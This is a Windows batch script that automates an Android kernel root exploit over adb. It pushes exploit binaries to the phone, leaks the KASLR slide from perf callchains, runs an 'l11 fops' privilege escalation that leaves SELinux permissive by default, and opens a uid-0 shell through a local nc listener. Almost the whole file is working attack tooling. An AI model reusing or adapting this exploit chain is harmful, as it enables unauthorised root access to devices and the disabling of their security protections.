@echo off
setlocal EnableExtensions EnableDelayedExpansion
rem %~dp0 must be read BEFORE the argument loop: `shift` rotates %0 as well as
rem %1..%9, so %~dp0 evaluated after parsing points at the last argument and
rem every path below silently becomes relative to the current directory.
set "HERE=%~dp0"
rem ===========================================================================
rem rootshell.cmd - uid 0 shell over adb, from cmd.exe, no PowerShell.
rem
rem   rootshell.cmd                      interactive root console
rem   rootshell.cmd -c "id; getenforce"  one command, prints the receipt first
rem   rootshell.cmd -r                   attach to a listener already running
rem   rootshell.cmd -f                   ignore the cached slide for this boot
rem   rootshell.cmd -e                   restore SELinux enforcing afterwards
rem   rootshell.cmd -slide 0x108000      force a slide
rem   rootshell.cmd -s SERIAL            pick a device (default: first attached)
rem   rootshell.cmd -p PORT              listen on another port
rem
rem The client is /system/bin/nc on the phone talking to 127.0.0.1, so there is
rem no "adb forward" step and nothing on the PC needs a TCP stack.
rem ===========================================================================

set "SERIAL="
set "PORT=27183"
set "CMD="
set "REATTACH=0"
set "FRESH=0"
set "SLIDE="
set "ENFORCE=0"
set "TRIES=8"
set "WAIT=60"

:parse
if "%~1"=="" goto parsed
if /i "%~1"=="-s"     ( set "SERIAL=%~2" & shift & shift & goto parse )
if /i "%~1"=="-c"     ( set "CMD=%~2" & shift & shift & goto parse )
if /i "%~1"=="-p"     ( set "PORT=%~2" & shift & shift & goto parse )
if /i "%~1"=="-slide" ( set "SLIDE=%~2" & shift & shift & goto parse )
if /i "%~1"=="-r"     ( set "REATTACH=1" & shift & goto parse )
if /i "%~1"=="-f"     ( set "FRESH=1" & shift & goto parse )
if /i "%~1"=="-e"     ( set "ENFORCE=1" & shift & goto parse )
if /i "%~1"=="-h"     goto usage
if /i "%~1"=="-?"     goto usage
if /i "%~1"=="--help" goto usage
echo rootshell: unknown option %~1
goto usage

:usage
echo.
echo   rootshell.cmd [-s SERIAL] [-c "cmd"] [-r] [-f] [-e] [-slide 0x...] [-p PORT]
echo.
echo   -c "id; getenforce"  run one command and print its output
echo   -r                   attach to a listener that is already running
echo   -f                   ignore the cached slide (it is per boot)
echo   -e                   put SELinux back to enforcing after the run
echo.
exit /b 2

:parsed
set "TMPD=%TEMP%\a71-root"
if not exist "%TMPD%" mkdir "%TMPD%" >nul 2>&1

where adb >nul 2>&1
if errorlevel 1 ( echo rootshell: adb is not on PATH & exit /b 1 )

for %%f in (l11 slide blmap.bin perfleak rsh root.sh nc-run.sh) do (
    if not exist "%HERE%%%f" (
        echo rootshell: %%f is missing from %HERE%
        echo             run build.sh   ^(docker, aarch64^)
        exit /b 1
    )
)

if not "%SERIAL%"=="" goto have_serial
for /f "usebackq tokens=1,2" %%a in (`adb devices`) do if "%%b"=="device" set "SERIAL=%%a"
:have_serial
if "%SERIAL%"=="" ( echo rootshell: no device attached & exit /b 1 )

set "DEV="
for /f "usebackq delims=" %%a in (`adb -s %SERIAL% shell getprop ro.product.device 2^>nul`) do set "DEV=%%a"
set "ENF="
for /f "usebackq delims=" %%a in (`adb -s %SERIAL% shell cat /sys/fs/selinux/enforce 2^>nul`) do set "ENF=%%a"
echo device : %SERIAL%  (%DEV%)
echo selinux: enforce=%ENF%

set "PARKED=0"
for /f "usebackq delims=" %%a in (`adb -s %SERIAL% shell "ps -A -o NAME 2>/dev/null ^| grep -c '^l11$'"`) do set "PARKED=%%a"
if not "%PARKED%"=="0" echo note   : %PARKED% parked l11 process^(es^) - reboot when convenient

if "%REATTACH%"=="1" goto attach

rem ------------------------------------------------------------- push ----

for %%f in (l11 slide blmap.bin perfleak) do (
    adb -s %SERIAL% push "%HERE%%%f" /data/local/tmp/%%f >nul 2>&1
    if errorlevel 1 ( echo rootshell: push %%f failed & exit /b 1 )
)
adb -s %SERIAL% shell "chmod 755 /data/local/tmp/l11 /data/local/tmp/slide /data/local/tmp/perfleak"

rem ------------------------------------------------------------ slide ----

if not "%SLIDE%"=="" (
    echo slide  : %SLIDE% ^(from -slide^)
    goto slide_cached
)
set "BOOTID="
for /f "usebackq delims=" %%a in (`adb -s %SERIAL% shell cat /proc/sys/kernel/random/boot_id 2^>nul`) do set "BOOTID=%%a"
set "CACHED="
if exist "%TMPD%\slide.txt" set /p CACHED=<"%TMPD%\slide.txt"
if "%FRESH%"=="0" if not "%CACHED%"=="" (
    for /f "tokens=1,2" %%a in ("!CACHED!") do if "%%a"=="%BOOTID%" set "SLIDE=%%b"
)
if not "%SLIDE%"=="" (
    echo slide  : %SLIDE% ^(cached for this boot^)
    goto slide_cached
)

echo slide  : deriving from perf callchains...
rem A wrong slide is not a miss: l11's very first slide-dependent access is a
rem wild kernel write, and the phone hard-reset on 2026-12-09 doing exactly
rem that.  So a candidate is only used after a *second, independent* sample set
rem produces the same answer, and slide.c refuses anything below 30% of the
rem observed call pairs (a noise answer scores ~6%, the truth ~54%).
set "PICK="
set "N=0"
:slide_try
set /a N+=1
if !N! gtr 8 (
    echo rootshell: could not confirm the KASLR slide from perf ^(8 samples^)
    echo             refusing to run the exploit with an unverified slide
    exit /b 1
)
adb -s %SERIAL% shell "cd /data/local/tmp; CHAINS=1 ./perfleak > perf!N!.txt 2>&1" >nul 2>&1
set "SL="
set "SC="
for /f "usebackq tokens=1,2,3" %%a in (`adb -s %SERIAL% shell "cd /data/local/tmp; ./slide perf!N!.txt blmap.bin"`) do if "%%a"=="SLIDE" ( set "SL=%%b" & set "SC=%%c" )
if not defined SL goto slide_weak
if /i not "!SL:~0,2!"=="0x" goto slide_weak
if not defined PICK (
    set "PICK=!SL!"
    echo          sample !N!: SLIDE !SL! !SC! ^(needs a confirming sample^)
    goto slide_try
)
if /i "!SL!"=="!PICK!" (
    set "SLIDE=!PICK!"
    echo          sample !N!: SLIDE !SL! !SC! ^(confirmed^)
    goto slide_ready
)
echo          sample !N!: SLIDE !SL! !SC! disagrees with !PICK! - starting over
set "PICK="
goto slide_try

:slide_weak
echo          sample !N!: scorer refused this sample
if !N! lss 8 goto slide_try
echo rootshell: no usable perf sample after 8 tries - the phone may still be busy
exit /b 1

:slide_ready
> "%TMPD%\slide.txt" echo %BOOTID% %SLIDE%
echo slide  : %SLIDE%

:slide_cached

rem -------------------------------------------------------------- rsh ----

rem A fresh name every run: a reused /data/.l11/rsh picked up
rem u:object_r:system_data_file:s0 at some point, and under enforcing SELinux
rem `adb push` onto that inode is denied ("stat failed ... Permission denied")
rem even though the directory is 0777 and new files work.  A unique name also
rem means a stale root-owned copy can never block the push.
set "RSHNAME=rsh.%RANDOM%%RANDOM%"
echo rsh    : pushing /data/.l11/%RSHNAME%
adb -s %SERIAL% shell "mkdir -p /data/.l11 2>/dev/null; chmod 0777 /data/.l11 2>/dev/null"
adb -s %SERIAL% push "%HERE%rsh" /data/.l11/%RSHNAME% >nul 2>&1
if errorlevel 1 (
    echo rootshell: rsh push failed - /data/.l11 is:
    adb -s %SERIAL% shell "ls -lZ /data/.l11"
    exit /b 1
)
adb -s %SERIAL% shell "chmod 755 /data/.l11/%RSHNAME%"
set "RSHSZ=0"
for %%A in ("%HERE%rsh") do set "RSHSZ=%%~zA"
set "GOT=0"
for /f "usebackq delims=" %%a in (`adb -s %SERIAL% shell "wc -c < /data/.l11/%RSHNAME%"`) do set "GOT=%%a"
set "GOT=%GOT: =%"
if not "%GOT%"=="%RSHSZ%" (
    echo rootshell: rsh landed as %GOT% bytes, expected %RSHSZ%
    exit /b 1
)

adb -s %SERIAL% push "%HERE%root.sh" /data/local/tmp/root.sh >nul 2>&1
if errorlevel 1 ( echo rootshell: root.sh push failed & exit /b 1 )
adb -s %SERIAL% shell "sed -e s/__PORT__/%PORT%/ -e s/__RSH__/%RSHNAME%/ /data/local/tmp/root.sh > /data/local/tmp/root2.sh; mv /data/local/tmp/root2.sh /data/local/tmp/root.sh; chmod 755 /data/local/tmp/root.sh"

rem ----------------------------------------------------------- exploit ----

set "PERM=L11_KEEP_PERMISSIVE=1"
if "%ENFORCE%"=="1" set "PERM="
echo exploit: l11 fops  slide=%SLIDE%  port=%PORT%
set "OK=0"

for /l %%i in (1,1,%TRIES%) do (
    if "!OK!"=="0" (
        adb -s %SERIAL% shell "rm -f /data/local/tmp/l11.out /data/.l11/ready"
        adb -s %SERIAL% shell "cd /data/local/tmp; L11_SLIDE=%SLIDE% L11_BOOT=1 L11_DETACH=1 L11_ROOT_SH=/data/local/tmp/root.sh %PERM% ./l11 fops </dev/null >/dev/null 2>&1"
        set "WHY="
        for /l %%t in (1,1,%WAIT%) do (
            if "!OK!"=="0" if "!WHY!"=="" (
                set "ST="
                for /f "usebackq delims=" %%s in (`adb -s %SERIAL% shell "if [ -f /data/.l11/ready ]; then echo READY; elif grep -q 'holding pid' /data/local/tmp/l11.out 2>/dev/null; then echo PARKED; else echo WAIT; fi"`) do set "ST=%%s"
                if "!ST!"=="READY" (
                    set "OK=1"
                ) else if not "!ST!"=="WAIT" (
                    set "WHY=!ST!"
                ) else (
                    ping -n 2 127.0.0.1 >nul
                )
            )
        )
        if "!OK!"=="1" (
            echo          attempt %%i: the root script ran
        ) else (
            set "LAST="
            for /f "usebackq delims=" %%w in (`adb -s %SERIAL% shell "tail -1 /data/local/tmp/l11.out 2>/dev/null"`) do set "LAST=%%w"
            echo          attempt %%i: !WHY!  !LAST!
            ping -n 2 127.0.0.1 >nul
        )
    )
)

if not "%OK%"=="1" (
    echo rootshell: the exploit never reached the root script; last lines:
    adb -s %SERIAL% shell "tail -20 /data/local/tmp/l11.out"
    exit /b 1
)

echo receipt:
adb -s %SERIAL% shell "cat /data/.l11/root-id 2>/dev/null"

rem ------------------------------------------------------------ attach ----

:attach
echo channel: /system/bin/nc 127.0.0.1:%PORT% ^(on the phone^)
if not "%CMD%"=="" goto one_shot
adb -s %SERIAL% shell "/system/bin/nc 127.0.0.1 %PORT%"
goto done

:one_shot
rem File protocol, not a pipe: adb shell hangs up the moment local stdin hits
rem EOF, which used to swallow the answer.  The commands go to the phone and nc
rem reads them from a file that ends with `exit`.
adb -s %SERIAL% push "%HERE%nc-run.sh" /data/local/tmp/nc-run.sh >nul 2>&1
if errorlevel 1 ( echo rootshell: could not push nc-run.sh & exit /b 1 )
>  "%TMPD%\rin.txt" echo(!CMD!
>> "%TMPD%\rin.txt" echo(exit
adb -s %SERIAL% push "%TMPD%\rin.txt" /data/local/tmp/rin.txt >nul 2>&1
adb -s %SERIAL% shell "sh /data/local/tmp/nc-run.sh %PORT% /data/local/tmp/rin.txt /data/local/tmp/rout.txt"
adb -s %SERIAL% shell "cat /data/local/tmp/rout.txt; rm -f /data/local/tmp/rin.txt /data/local/tmp/rout.txt"

:done
exit /b 0
